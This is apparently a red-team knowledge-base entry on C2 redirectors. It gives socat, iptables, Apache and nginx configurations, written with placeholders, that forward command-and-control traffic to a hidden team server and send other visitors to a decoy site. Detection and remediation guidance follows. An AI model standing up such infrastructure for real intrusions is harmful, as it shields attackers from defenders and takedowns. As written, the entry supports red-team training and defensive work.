---
id: COMM-C2-REDIRECTORS-INFRASTRUCTURE-HIDING
title: "C2 Redirectors (Infrastructure Hiding)"
category: command-and-control
attack: ["T1090.002", "T1090.004", "T1665"]
platforms: ["network", "linux"]
tags: ["redirector", "socat", "nginx", "apache"]
tools: ["socat", "nginx", "apache", "iptables"]
risk: low
---
# C2 Redirectors (Infrastructure Hiding)

> **ATT&CK:** T1090.002, T1090.004, T1665 · **Category:** Command & Control · **Platforms:** network, linux · **OPSEC risk:** low

## Overview

A redirector is a cheap, disposable host (often a VPS or cloud instance) placed between targets and the real C2 team server so defenders and takedowns only ever see the front-end IP/domain. Dumb redirectors blindly forward a port (socat/iptables), while filtering redirectors (Apache mod_rewrite, nginx) forward only requests that match the expected C2 URIs/headers and send everyone else to a benign decoy site. Operators also use CDNs/domain fronting so the SNI/visible host differs from the true origin, improving blend-in and resilience.

## Commands

```bash
# socat: simple TCP redirector forwarding 443 to the hidden team server.
socat TCP4-LISTEN:443,fork,reuseaddr TCP4:<TEAMSERVER>:443
# iptables: kernel-level port-forward redirector (lower overhead than socat).
sysctl -w net.ipv4.ip_forward=1
iptables -t nat -A PREROUTING -p tcp --dport 443 -j DNAT --to-destination <TEAMSERVER>:443
iptables -t nat -A POSTROUTING -j MASQUERADE
# Apache mod_rewrite/mod_proxy: forward valid C2 URIs, bounce everything else to a decoy.
RewriteEngine On
RewriteRule ^/<C2-URI>/.*$ https://<TEAMSERVER>%{REQUEST_URI} [P,L]
RewriteRule ^.*$ https://<DECOY-SITE>/ [L,R=302]
# nginx reverse-proxy redirector with the same allowlist-then-decoy pattern.
location /<C2-URI>/ { proxy_pass https://<TEAMSERVER>; proxy_ssl_verify off; }
location / { return 302 https://<DECOY-SITE>; }
# Verify only the intended URI proxies to the team server and other paths get the decoy.
curl -sk https://<REDIRECTOR>/<C2-URI>/test -H 'Host: <DOMAIN>'
```

## Detection & OPSEC

Redirectors hide the true origin but the front-end itself is attributable. Defenders and researchers fingerprint redirectors via Shodan/Censys (open ports, TLS cert details, default server banners), flag cheap/bulletproof VPS and cloud ASNs, and weight newly-registered or uncategorized domains. The beacon signature is unchanged by a redirector, so TLS inspection of the payload still detects the C2. Domain fronting / CDN abuse is detectable by SNI-vs-Host-header mismatch and by CDNs that increasingly block cross-origin fronting. Chained redirectors slow attribution but every hop is a takedown target, and certificate-transparency logs expose freshly issued front-end certs.

## Remediation

Enforce SNI inspection and alert on SNI/Host-header mismatches to catch domain fronting; many CDNs now let you block it outright. Scrutinize and sandbox traffic to newly-registered, uncategorized, and VPS/cloud-hosted destinations, and apply reputation/threat-intel feeds for known redirector infrastructure. Perform TLS interception so the forwarded beacon payload is still inspected regardless of the front-end. Egress-filter so only business-justified destinations are reachable, and feed passive-DNS + certificate-transparency monitoring to spot look-alike and freshly-stood-up front-end domains before they are used.

## References

- https://attack.mitre.org/techniques/T1090/
- https://attack.mitre.org/techniques/T1090/004/
- https://attack.mitre.org/techniques/T1665/
- https://github.com/bluscreenofjeff/Red-Team-Infrastructure-Wiki

